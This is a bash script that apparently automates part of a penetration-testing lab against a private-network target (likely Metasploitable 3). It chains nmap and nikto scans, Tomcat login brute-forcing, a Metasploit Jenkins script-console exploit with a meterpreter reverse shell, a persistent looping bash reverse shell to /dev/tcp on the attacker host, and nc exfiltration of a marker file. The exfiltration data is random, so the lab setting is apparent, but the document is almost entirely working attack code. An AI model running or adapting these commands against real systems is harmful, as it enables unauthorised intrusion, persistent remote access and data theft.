#!/bin/bash
# Kali: Part 4, a six stage attack chain against the target with a custom C2 and exfiltration step.
set -u
T=192.168.56.20
L=192.168.56.10
D=/tmp/p4
mkdir -p $D; rm -f $D/*.log $D/*.rc

echo "=== 4.1 reconnaissance ==="
nmap -sS -Pn -T4 --min-rate 800 -p- $T -oN /tmp/p4-nmap.txt > /dev/null 2>&1
grep -E '^[0-9]+/tcp' /tmp/p4-nmap.txt | head -30
echo "open ports: $(grep -cE '^[0-9]+/tcp +open' /tmp/p4-nmap.txt)"

echo "=== 4.2 web enumeration ==="
timeout 300 nikto -h http://$T/ -nointeractive -o /tmp/p4-nikto.txt > /tmp/p4-nikto-run.log 2>&1
echo "nikto rc=$?"
grep -E '^\+ /' /tmp/p4-nikto.txt | head -20

echo "=== 4.3 vulnerability scan with an auxiliary module ==="
cat > $D/scan.rc <<'RC'
setg RHOSTS 192.168.56.20
use auxiliary/scanner/http/tomcat_mgr_login
set RPORT 8080
set STOP_ON_SUCCESS true
set VERBOSE false
run
use auxiliary/scanner/smb/smb_version
run
exit -y
RC
timeout 240 msfconsole -q -n -r $D/scan.rc </dev/null 2>&1 | grep -E '\[.\]|Host|Tomcat|SMB|successful|Login' | head -20

echo "=== 4.4 initial foothold ==="
cat > $D/foothold.rc <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
use exploit/multi/http/jenkins_script_console
set RPORT 8484
set TARGETURI /
set PAYLOAD java/meterpreter/reverse_tcp
set LPORT 4446
set ExitOnSession false
exploit -j
sleep 45
sessions -l
exit -y
RC
timeout 240 msfconsole -q -n -r $D/foothold.rc </dev/null > $D/foothold.log 2>&1
grep -E 'session [0-9]+ opened|Exploit completed|Exploit failed' $D/foothold.log | tail -5

echo "=== 4.5 post exploitation ==="
cat > $D/post.rc <<'RC'
sessions -l
use post/multi/gather/env
set SESSION 1
run
use post/multi/gather/run_console_rc_file
exit -y
RC
timeout 180 msfconsole -q -n -r $D/post.rc </dev/null 2>&1 | head -40

echo "=== 4.6 persistent C2 channel ==="
cat > $D/c2.rc <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
use exploit/multi/http/jenkins_script_console
set RPORT 8484
set TARGETURI /
set PAYLOAD cmd/unix/reverse
set LPORT 4445
set ExitOnSession false
set COMMAND "nohup bash -c 'while true; do bash -i >& /dev/tcp/192.168.56.10/4445 0>&1; sleep 30; done' > /dev/null 2>&1 &"
exploit -j
sleep 40
sessions -l
exit -y
RC
timeout 240 msfconsole -q -n -r $D/c2.rc </dev/null 2>&1 | grep -E 'session|Exploit' | tail -5

echo "=== 4.7 exfiltration simulation ==="
head -c 400000 /dev/urandom > /tmp/ms3lab-exfil.bin
( echo "MS3LAB-EXFIL marker"; cat /tmp/ms3lab-exfil.bin ) > /tmp/ms3lab-payload.bin
timeout 30 nc -w 5 $L 9001 < /tmp/ms3lab-payload.bin; echo "nc_rc=$? (a listener on 9001 must be up)"
echo "=== END PART 4 ==="
